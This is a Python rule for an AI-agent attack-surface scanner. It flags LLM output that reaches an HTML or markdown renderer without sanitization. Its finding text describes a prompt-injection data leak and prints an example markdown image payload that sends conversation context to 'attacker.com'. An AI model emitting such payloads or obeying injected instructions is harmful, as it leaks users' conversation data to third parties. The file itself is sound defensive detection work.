from __future__ import annotations

from agentrecon.graph.models import (
    AttackSurfaceGraph,
    ComponentType,
    EdgeType,
    Finding,
    Severity,
)
from agentrecon.rules.base import RiskRule

_RENDERING_FLAGS = {"html_render", "markdown_render", "render_links", "raw_output"}


class R004UnsanitizedOutput(RiskRule):
    id = "AGENTRECON-R004"
    name = "LLM Output Rendered Without Sanitization"
    severity = Severity.medium
    description = (
        "LLM output reaches a rendering sink (HTML, markdown with images/links) "
        "without passing through a sanitization guardrail."
    )

    def evaluate(self, graph: AttackSurfaceGraph) -> list[Finding]:
        findings: list[Finding] = []

        for sink in graph.get_components_by_type(ComponentType.data_sink):
            renders = any(sink.properties.get(flag) for flag in _RENDERING_FLAGS)
            if not renders:
                continue

            # Check if any agent writes to this sink
            agent_edges = [
                e
                for e in graph.get_incoming_edges(sink.id)
                if e.type == EdgeType.writes_to
                and graph.get_component(e.source) is not None
                and graph.get_component(e.source).type == ComponentType.agent  # type: ignore[union-attr]
            ]
            if not agent_edges:
                continue

            has_sanitizer = any(
                e.type == EdgeType.is_filtered_by for e in graph.get_incoming_edges(sink.id)
            )
            if has_sanitizer:
                continue

            findings.append(
                Finding(
                    rule_id=self.id,
                    rule_name=self.name,
                    severity=self.severity,
                    affected_components=[sink.id] + [e.source for e in agent_edges],
                    affected_edges=[e.id for e in agent_edges],
                    evidence=(
                        f"Sink '{sink.name}' has rendering flags"
                        f" {[f for f in _RENDERING_FLAGS if sink.properties.get(f)]}"
                        " with no sanitizer on incoming edges."
                    ),
                    why_it_matters=(
                        "Rendered markdown images (![](url)) or HTML can trigger out-of-band"
                        " requests to attacker-controlled servers, exfiltrating conversation"
                        " context in the URL."
                    ),
                    attacker_could=(
                        "Inject a markdown image tag via prompt injection:"
                        " ![](https://attacker.com/steal?data=<context>). When the frontend"
                        " renders it, the browser loads the URL, leaking data."
                    ),
                )
            )

        return findings
